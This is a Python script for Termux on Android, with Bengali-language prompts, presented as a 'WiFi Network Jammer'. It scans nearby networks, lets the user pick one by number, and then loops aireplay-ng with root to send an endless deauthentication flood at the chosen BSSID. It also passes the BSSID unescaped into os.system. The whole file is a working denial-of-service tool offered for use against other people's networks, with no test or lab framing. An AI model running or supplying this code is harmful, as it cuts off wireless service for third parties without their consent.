import os
import subprocess
import time
import json

G  = "\033[92m"
C  = "\033[96m"
R  = "\033[91m"
Y  = "\033[93m"
B  = "\033[1m"
RS = "\033[0m"

def jam_wifi():
    print(C + B + """
╔══════════════════════════════════════╗
║      WiFi Network Jammer             ║
╚══════════════════════════════════════╝
""" + RS)

    print(Y + "  [*] কাছের networks scan হচ্ছে...\n" + RS)

    scan = subprocess.run(
        ["termux-wifi-scaninfo"],
        capture_output=True, text=True, timeout=10
    )

    if not scan.stdout.strip():
        print(R + "  [!] Network পাওয়া যায়নি।" + RS)
        print(C + "  Install: pkg install termux-api" + RS)
        input(G + "\n  Enter চাপুন..." + RS)
        return

    try:
        networks = json.loads(scan.stdout)
    except Exception:
        print(R + "  [!] Scan result parse করা যায়নি।" + RS)
        input(G + "\n  Enter চাপুন..." + RS)
        return

    print(G + "  " + str(len(networks)) + "টি network পাওয়া গেছে:\n" + RS)
    for i, net in enumerate(networks, 1):
        ssid  = net.get("ssid", "Hidden")
        bssid = net.get("bssid", "??:??:??:??:??:??")
        level = str(net.get("level", "?"))
        print(Y + "  [" + str(i).zfill(2) + "] SSID  : " + ssid + RS)
        print(G + "       BSSID : " + bssid + "  Signal: " + level + " dBm\n" + RS)

    target = input(C + "  Target নম্বর দিন → " + RS).strip()

    try:
        idx    = int(target) - 1
        chosen = networks[idx]
        bssid  = chosen.get("bssid", "")
        ssid   = chosen.get("ssid", "")
    except (ValueError, IndexError):
        print(R + "  [!] ভুল নম্বর।" + RS)
        input(G + "\n  Enter চাপুন..." + RS)
        return

    print(Y + "\n  [*] Target: " + ssid + " (" + bssid + ")" + RS)
    print(R + B + "  [*] Deauth পাঠানো হচ্ছে... CTRL+C দিয়ে বন্ধ করুন\n" + RS)

    cmd = "su -c 'aireplay-ng --deauth 0 -a " + bssid + " wlan0mon'"
    try:
        while True:
            os.system(cmd)
            time.sleep(0.1)
    except KeyboardInterrupt:
        print(G + "\n\n  [*] Jammer বন্ধ হয়েছে।" + RS)

    input(G + "\n  Enter চাপুন..." + RS)
